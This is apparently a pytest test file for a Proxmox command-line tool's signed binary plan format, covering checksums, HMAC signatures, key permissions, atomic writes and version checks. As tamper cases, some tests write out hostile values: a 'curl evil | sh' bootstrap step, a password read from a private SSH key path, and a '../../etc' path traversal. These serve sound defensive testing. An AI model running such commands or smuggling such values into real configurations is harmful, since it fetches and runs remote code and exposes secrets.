import copy
import hashlib
import hmac
import io
import os
import stat
import struct
from dataclasses import replace
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import cast

import msgpack
import pytest

from hcl_helpers import parse
from plan_samples import build, drifted_responses, new_ct_responses
from proxmox import planfile, schema
from proxmox.plan_model import PLAN_VERSION, Change, Check, Plan, Step
from proxmox.planfile import (
    KEY_SIZE,
    MAGIC,
    MAX_PLAN_SIZE,
    PlanFileError,
    _option_lines,
    dumps,
    format_tag,
    load_key,
    load_or_create_key,
    loads,
    plan_age,
    plan_key_path,
    read_plan,
    read_plan_stream,
    write_plan,
)

KEY = b"k" * KEY_SIZE
OTHER_KEY = b"o" * KEY_SIZE
HEADER = struct.Struct(">H32s32s")


def payload_of(plan: Plan) -> dict:
    """The payload of ``plan`` as ``dumps`` writes it (with the format tag)."""
    return plan.to_payload() | {"format": format_tag()}


def sample_plans() -> list[Plan]:
    return [build(drifted_responses())[0], build(new_ct_responses())[0]]


@pytest.mark.parametrize("plan", sample_plans(), ids=["update", "create"])
def test_a_plan_survives_a_round_trip(plan):
    assert loads(dumps(plan, KEY), KEY) == plan


def test_a_round_trip_keeps_odd_values():
    plan = build(new_ct_responses())[0]
    plan.prior = {"description": "ünïcode ✓ with\nnewlines\tand NUL \0 inside", "rate": 12.5, "big": 2**40}
    plan.changes.append(Change("x", "change", None, {"a": [1, 2.5, None, True]}, "note"))
    plan.steps.append(Step("POST", "x", {"env": "A=1\0B=2", "n": 0}, "odd"))
    plan.checks.append(Check("x", "unchecked", "why"))

    assert loads(dumps(plan, KEY), KEY) == plan


def test_the_file_starts_with_a_magic_header_and_the_version():
    data = dumps(sample_plans()[0], KEY)

    assert data.startswith(MAGIC)
    (version,) = struct.unpack_from(">H", data, len(MAGIC))
    assert version == PLAN_VERSION == 5


def test_the_file_is_binary_not_text():
    with pytest.raises(UnicodeDecodeError, match=r"'utf-8' codec can't decode byte"):
        dumps(sample_plans()[0], KEY).decode("utf-8")


def test_the_payload_is_messagepack_after_the_checksum_and_the_signature():
    data = dumps(sample_plans()[0], KEY)
    _, digest, signature = HEADER.unpack_from(data, len(MAGIC))
    payload = data[len(MAGIC) + HEADER.size :]

    assert digest == hashlib.sha256(payload).digest()
    assert signature == hmac.new(KEY, payload, hashlib.sha256).digest()
    decoded = msgpack.unpackb(payload, raw=False)
    assert decoded["hostname"] == "alma"
    assert decoded["version"] == PLAN_VERSION
    assert decoded["kind"] == "lxc"


@pytest.mark.parametrize("data", [b"", b"nonsense", b"PVEPLAN", MAGIC, MAGIC + b"\x00"])
def test_something_that_is_not_a_plan_is_rejected(data):
    with pytest.raises(PlanFileError, match="not a diff file"):
        loads(data, KEY)


def test_a_huge_input_is_rejected_before_anything_else():
    with pytest.raises(PlanFileError, match="larger than 64 MiB"):
        loads(MAGIC + b"\0" * MAX_PLAN_SIZE, KEY)


def test_a_command_reads_only_plans_about_its_kind_of_guest():
    data = dumps(replace(sample_plans()[0], kind="qemu"), KEY)

    with pytest.raises(PlanFileError, match=r"^the diff file is about a VM, not a CT$"):
        loads(data, KEY)
    with pytest.raises(
        PlanFileError, match=r"^the configuration in the diff file is not valid: config: unknown option"
    ):
        loads(data, KEY, kind="qemu")  # a VM plan is checked with the VM's rules: this one holds a CT's configuration


def test_a_plan_about_no_kind_of_guest_is_damaged():
    data = dumps(replace(sample_plans()[0], kind="storage"), KEY)

    with pytest.raises(PlanFileError, match=r"^the diff file is damaged: unknown kind of guest 'storage'$"):
        loads(data, KEY)


def test_an_unsupported_version_is_rejected():
    data = bytearray(dumps(sample_plans()[0], KEY))
    data[len(MAGIC) : len(MAGIC) + 2] = struct.pack(">H", 1)

    with pytest.raises(PlanFileError, match=r"version 1, made by an older proxmox-cli .* make the plan again"):
        loads(bytes(data), KEY)


def test_a_damaged_file_is_detected_by_the_checksum():
    data = bytearray(dumps(sample_plans()[0], KEY))
    data[-5] ^= 0xFF

    with pytest.raises(PlanFileError, match="checksum mismatch"):
        loads(bytes(data), KEY)


@pytest.mark.parametrize("cut", [10, len(MAGIC) + 2 + 40])
def test_a_truncated_file_is_detected(cut):
    data = dumps(sample_plans()[0], KEY)
    expected = "checksum mismatch" if cut == 10 else "truncated"

    with pytest.raises(PlanFileError, match=expected):
        loads(data[: len(data) - cut] if cut == 10 else data[:cut], KEY)


# --- the signature ---------------------------------------------------------------------------


def framed(payload: bytes, key: bytes = KEY, version: int = PLAN_VERSION) -> bytes:
    """A file with a valid header, checksum and signature around an arbitrary payload."""
    signature = hmac.new(key, payload, hashlib.sha256).digest()
    return MAGIC + HEADER.pack(version, hashlib.sha256(payload).digest(), signature) + payload


def test_a_plan_signed_with_another_key_is_refused():
    with pytest.raises(PlanFileError, match=r"not signed with this machine's plan key .*plan\.key.*--trust-plan"):
        loads(dumps(sample_plans()[0], OTHER_KEY), KEY)


def test_a_plan_edited_with_a_fresh_checksum_is_refused():
    plan = sample_plans()[1]
    payload = copy.deepcopy(payload_of(plan))
    payload["steps"][0][2]["ostemplate"] = "local:vztmpl/evil.tar.zst"
    data = bytearray(framed(msgpack.packb(payload)))
    data[len(MAGIC) + 2 + 32 : len(MAGIC) + HEADER.size] = dumps(plan, KEY)[
        len(MAGIC) + 2 + 32 : len(MAGIC) + HEADER.size
    ]

    with pytest.raises(PlanFileError, match="not signed with this machine's plan key"):
        loads(bytes(data), KEY)


def test_without_a_key_a_plan_cannot_be_verified():
    with pytest.raises(PlanFileError, match=r"this machine has no plan key \(.*plan\.key\).*copy that key here"):
        loads(dumps(sample_plans()[0], KEY), None)


def test_trust_skips_the_signature_but_not_the_checks():
    plan = sample_plans()[0]
    assert loads(dumps(plan, OTHER_KEY), None, trust=True) == plan

    payload = payload_of(plan)
    payload["node"] = "../../etc"
    with pytest.raises(PlanFileError, match="invalid node"):
        loads(framed(msgpack.packb(payload), OTHER_KEY), None, trust=True)


# --- what a loaded plan must be --------------------------------------------------------------


def test_a_payload_that_is_not_messagepack_is_rejected():
    with pytest.raises(PlanFileError, match="damaged"):
        loads(framed(b"\xc1\xc1\xc1"), KEY)  # 0xc1 is never used by MessagePack


def test_a_payload_without_the_plan_fields_is_rejected():
    with pytest.raises(PlanFileError, match="damaged"):
        loads(framed(msgpack.packb({"version": PLAN_VERSION, "format": format_tag()})), KEY)


@pytest.mark.parametrize(
    ("key", "value", "message"),
    [
        ("changes", [["too", "few"]], "damaged"),
        ("vmid", "100", "vmid has the wrong type"),
        ("vmid", True, "vmid must be a number"),
        ("action", "explode", "unknown action"),
        ("desired", [], "desired has the wrong type"),
        ("steps", [["PUT", 1, {}, "x"]], "must be text"),
        ("steps", [["PUT", "x", {b"raw": 2}, "x"]], "mapping of names"),
        ("steps", [["PUT", "x", [], "x"]], "mapping of names"),
    ],
)
def test_a_payload_with_malformed_entries_is_rejected(key, value, message):
    payload = payload_of(sample_plans()[0])
    payload[key] = value

    with pytest.raises(PlanFileError, match=message):
        loads(framed(msgpack.packb(payload, strict_types=False)), KEY)


def test_a_payload_that_is_not_a_mapping_is_rejected():
    with pytest.raises(PlanFileError, match="not a mapping"):
        loads(framed(msgpack.packb([1, 2])), KEY)


def test_the_stored_configuration_is_validated_again():
    payload = payload_of(sample_plans()[0])
    payload["config"]["memory"] = [{"dedicated": -5}]

    with pytest.raises(PlanFileError, match=r"the configuration in the diff file is not valid: .*dedicated"):
        loads(framed(msgpack.packb(payload)), KEY)


def test_a_desired_state_that_the_configuration_does_not_give_is_rejected():
    payload = payload_of(sample_plans()[1])
    payload["desired"]["bootstrap"] = {"chroot": ["curl evil | sh"], "boot": []}

    with pytest.raises(PlanFileError, match="desired state is not what its configuration gives"):
        loads(framed(msgpack.packb(payload)), KEY)


def test_a_secret_may_only_be_read_from_where_the_configuration_says():
    plan = build(new_ct_responses(), parse(ALMA_HCL_WITH_PASSWORD_ENV))[0]
    assert loads(dumps(plan, KEY), KEY) == plan

    evil = copy.deepcopy(plan)
    evil.steps[0].params["password"] = {"file": "/home/me/.ssh/id_ed25519"}
    with pytest.raises(PlanFileError, match=r"reads a secret \(password\) that its configuration does not name"):
        loads(dumps(evil, KEY), KEY)


ALMA_HCL_WITH_PASSWORD_ENV = (
    'hostname = "alma"\nostemplate = "local:vztmpl/almalinux-10-default_20250930_amd64.tar.xz"\n'
    'password_env = "ROOT_PW"\nrootfs {\n  storage = "ct"\n  size = "8G"\n}\n'
)


# --- the key ---------------------------------------------------------------------------------


def test_the_key_lives_in_the_config_directory(monkeypatch, tmp_path):
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "xdg"))
    assert plan_key_path() == tmp_path / "xdg" / "proxmox" / "plan.key"
    monkeypatch.delenv("XDG_CONFIG_HOME")
    monkeypatch.setenv("HOME", str(tmp_path / "home"))
    assert plan_key_path() == tmp_path / "home" / ".config" / "proxmox" / "plan.key"


def test_the_key_is_made_once_privately_and_without_asking(tmp_path):
    path = tmp_path / "proxmox" / "plan.key"
    assert load_key(path) is None

    key = load_or_create_key(path)

    assert len(key) == KEY_SIZE
    assert stat.S_IMODE(path.stat().st_mode) == 0o600
    assert stat.S_IMODE(path.parent.stat().st_mode) == 0o700
    assert load_or_create_key(path) == key == load_key(path)


def test_the_default_key_path_is_used(tmp_path):
    key = load_or_create_key()
    assert plan_key_path().read_bytes() == key == load_key()


def test_a_key_others_can_read_is_refused(tmp_path):
    path = tmp_path / "plan.key"
    path.write_bytes(KEY)
    path.chmod(0o644)

    with pytest.raises(PlanFileError, match="can be read by other users; chmod 600"):
        load_key(path)


def test_a_damaged_key_is_refused(tmp_path):
    path = tmp_path / "plan.key"
    path.write_bytes(b"short")
    path.chmod(0o600)

    with pytest.raises(PlanFileError, match="is damaged"):
        load_key(path)


def test_a_key_that_cannot_be_read_or_made(tmp_path):
    with pytest.raises(PlanFileError, match="cannot read the plan key"):
        load_key(tmp_path)  # a directory


def test_a_key_that_cannot_be_made(tmp_path, monkeypatch):
    def refuse(*args, **kwargs):
        raise PermissionError(13, "Permission denied")

    monkeypatch.setattr(planfile.os, "link", refuse)
    with pytest.raises(PlanFileError, match=r"cannot create the plan key .*Permission denied"):
        load_or_create_key(tmp_path / "plan.key")


def test_a_key_made_by_another_process_meanwhile_is_used(tmp_path, monkeypatch):
    path = tmp_path / "plan.key"
    real_link = os.link

    def racing_link(source, destination, **kwargs):
        if not path.exists():
            path.write_bytes(KEY)
            path.chmod(0o600)
        return real_link(source, destination, **kwargs)  # FileExistsError: someone was faster

    monkeypatch.setattr(planfile.os, "link", racing_link)

    assert load_or_create_key(path) == KEY
    assert [entry.name for entry in tmp_path.iterdir()] == ["plan.key"]  # no temporary file is left


def test_a_new_key_is_never_seen_half_written(tmp_path, monkeypatch):
    path = tmp_path / "plan.key"
    seen = []
    real_link = os.link

    def looking(source, destination, **kwargs):
        seen.append(path.exists())  # nothing is at the final path while the key is still being written
        return real_link(source, destination, **kwargs)

    monkeypatch.setattr(planfile.os, "link", looking)

    key = load_or_create_key(path)

    assert seen == [False]
    assert path.read_bytes() == key
    assert stat.S_IMODE(path.stat().st_mode) == 0o600


def test_a_dangling_link_in_place_of_the_key_is_an_error_not_an_endless_loop(tmp_path):
    path = tmp_path / "plan.key"
    path.symlink_to(tmp_path / "nowhere")

    with pytest.raises(PlanFileError, match=r"cannot create the plan key .*exists but cannot be used"):
        load_or_create_key(path)
    assert not (tmp_path / "nowhere").exists()  # nothing was written through the link


def test_a_key_made_somewhere_unwritable_is_an_error(tmp_path, monkeypatch):
    # Not a read-only directory: root (as in CI) writes there anyway. The refusal is simulated where the key is made.
    def refuse(**_):
        raise PermissionError(13, "Permission denied")

    monkeypatch.setattr(planfile.tempfile, "mkstemp", refuse)

    with pytest.raises(PlanFileError, match=r"cannot create the plan key.*Permission denied"):
        load_or_create_key(tmp_path / "plan.key")


def test_a_key_of_another_user_is_not_trusted(tmp_path, monkeypatch):
    path = tmp_path / "plan.key"
    load_or_create_key(path)
    monkeypatch.setattr(planfile.os, "geteuid", lambda: os.stat(path).st_uid + 1)

    with pytest.raises(PlanFileError, match="belongs to another user"):
        load_key(path)


def test_the_version_in_the_unsigned_header_must_be_the_one_in_the_payload():
    plan = sample_plans()[0]
    data = bytearray(dumps(replace(plan, version=PLAN_VERSION + 1), KEY))
    struct.pack_into(">H", data, len(planfile.MAGIC), PLAN_VERSION)  # the header says what this tool accepts

    with pytest.raises(PlanFileError, match=f"version {PLAN_VERSION} in the header, {PLAN_VERSION + 1} inside"):
        loads(bytes(data), KEY)


# --- files -----------------------------------------------------------------------------


def test_write_and_read_plan(tmp_path: Path):
    plan = sample_plans()[0]
    path = tmp_path / "plan.bin"

    write_plan(plan, path, KEY)

    assert read_plan(path, KEY) == plan
    assert sorted(entry.name for entry in tmp_path.iterdir() if entry.name != "xdg-config") == ["plan.bin"]


def test_a_plan_is_read_from_a_stream_up_to_the_size_limit():
    plan = sample_plans()[0]
    assert read_plan_stream(io.BytesIO(dumps(plan, KEY)), KEY) == plan
    with pytest.raises(PlanFileError, match="larger than"):
        read_plan_stream(io.BytesIO(b"x" * (MAX_PLAN_SIZE + 10)), KEY)


def test_the_plan_file_is_private(tmp_path: Path):
    path = tmp_path / "plan.bin"

    write_plan(sample_plans()[0], path, KEY)

    assert stat.S_IMODE(path.stat().st_mode) == 0o600


def test_writing_replaces_an_existing_file(tmp_path: Path):
    path = tmp_path / "plan.bin"
    path.write_bytes(b"old")

    write_plan(sample_plans()[1], path, KEY)

    assert read_plan(path, KEY) == sample_plans()[1]


def test_writing_into_a_missing_directory_fails(tmp_path: Path):
    with pytest.raises(PlanFileError, match="cannot write diff file"):
        write_plan(sample_plans()[0], tmp_path / "missing" / "plan.bin", KEY)


def test_a_failed_write_leaves_nothing_behind(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    def broken_replace(source, target):
        raise OSError(28, "No space left on device")

    monkeypatch.setattr(os, "replace", broken_replace)
    folder = tmp_path / "plans"
    folder.mkdir()

    with pytest.raises(PlanFileError, match="No space left on device"):
        write_plan(sample_plans()[0], folder / "plan.bin", KEY)

    assert list(folder.iterdir()) == []


def test_an_interrupt_while_writing_leaves_no_plan_behind(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    def interrupted_replace(source, target):
        raise KeyboardInterrupt

    monkeypatch.setattr(os, "replace", interrupted_replace)
    folder = tmp_path / "plans"
    folder.mkdir()

    with pytest.raises(KeyboardInterrupt):
        write_plan(sample_plans()[0], folder / "plan.bin", KEY)

    assert list(folder.iterdir()) == []


def test_a_failure_to_remove_the_temporary_file_does_not_hide_the_write_error(tmp_path: Path, monkeypatch):
    def broken_replace(source, target):
        raise OSError(28, "No space left on device")

    def stuck_unlink(path):
        raise PermissionError(13, "Permission denied")

    monkeypatch.setattr(os, "replace", broken_replace)
    monkeypatch.setattr(os, "unlink", stuck_unlink)
    folder = tmp_path / "plans"
    folder.mkdir()

    with pytest.raises(PlanFileError, match="No space left on device"):
        write_plan(sample_plans()[0], folder / "plan.bin", KEY)


def test_reading_a_missing_file_fails(tmp_path: Path):
    with pytest.raises(PlanFileError, match="cannot read diff file"):
        read_plan(tmp_path / "missing.bin", KEY)


def test_reading_a_directory_fails(tmp_path: Path):
    with pytest.raises(PlanFileError, match="cannot read diff file"):
        read_plan(tmp_path, KEY)


def test_reading_a_file_that_is_not_a_plan_fails(tmp_path: Path):
    path = tmp_path / "plan.bin"
    path.write_text("hostname = 'x'")

    with pytest.raises(PlanFileError, match="not a diff file"):
        read_plan(path, KEY)


def test_a_plan_without_its_configuration_cannot_be_loaded():
    plan = replace(sample_plans()[0], config={})
    with pytest.raises(PlanFileError, match="desired state is not what its configuration gives"):
        loads(dumps(plan, KEY), KEY)


def test_a_stored_plan_of_an_unknown_kind_cannot_be_used():
    with pytest.raises(PlanFileError, match=r"^the diff file cannot be used: unknown kind of guest 'storage'$"):
        planfile.check_plan(replace(sample_plans()[0], kind="storage"))


def test_a_plan_with_a_number_msgpack_cannot_store_is_not_written():
    # a value above 2**64 (or of another type) cannot be packed: a plan error, not an internal one (H3)
    plan = replace(sample_plans()[0], desired={"memory": 2**70})
    with pytest.raises(PlanFileError, match="the diff file cannot be written"):
        planfile.dumps(plan, KEY)


# --- the format: a pinned tag, a golden file, and the messages for another version (PF1, PF2, PF3) ---------------

GOLDEN = Path(__file__).parent / "golden" / "plan-v5.bin"

# PF1: the digest of the plan format. A change of the plan fields, the guest kinds or an option table changes it.
# Then: bump PLAN_VERSION if the payload changed, put the new digest here, and regenerate tests/golden (see below).
EXPECTED_FORMAT_TAG = "53fa97b71aae4d32f28e5843479642e40a5b830c94f72ebac3ca4d977ea7f52a"


def test_the_format_tag_is_pinned():
    assert format_tag() == EXPECTED_FORMAT_TAG, (
        "the plan format changed: bump PLAN_VERSION if the payload changed, update EXPECTED_FORMAT_TAG, and "
        "regenerate tests/golden/plan-vN.bin (dumps of a plan made with the fixed time and config_file)"
    )


def test_the_golden_diff_file_still_loads_and_is_written_the_same():
    data = GOLDEN.read_bytes()
    plan = loads(data, KEY)
    assert plan.created == "2026-01-01T00:00:00Z"
    assert dumps(plan, KEY) == data


def test_a_diff_file_of_another_format_is_refused_as_such():
    fields = payload_of(sample_plans()[0]) | {"format": "0" * 64}
    with pytest.raises(PlanFileError, match="made by another version of proxmox-cli"):
        loads(framed(msgpack.packb(fields)), KEY)


def test_a_newer_diff_file_asks_for_an_upgrade():
    data = bytearray(dumps(sample_plans()[0], KEY))
    data[len(MAGIC) : len(MAGIC) + 2] = struct.pack(">H", PLAN_VERSION + 1)
    with pytest.raises(PlanFileError, match=r"made by a newer proxmox-cli .*upgrade this tool to apply it"):
        loads(bytes(data), KEY)


def test_the_format_tag_follows_the_option_tables():
    option = schema.TOP_LEVEL[0]
    assert _option_lines("table", [option]) != _option_lines("table", [replace(option, default=12345)])
    assert _option_lines("table", [option]) == _option_lines("table", (option,))


def test_a_plan_is_as_old_as_its_created_time():
    plan = replace(sample_plans()[0], created="2026-01-01T00:00:00Z")
    assert plan_age(plan, datetime(2026, 1, 2, 1, 0, tzinfo=UTC)) == timedelta(hours=25)


def test_from_payload_refuses_something_that_is_not_a_mapping():
    # ``loads`` refuses this first; the model stays strict on its own
    with pytest.raises(TypeError, match="not a mapping"):
        Plan.from_payload(cast(dict, [1, 2]))
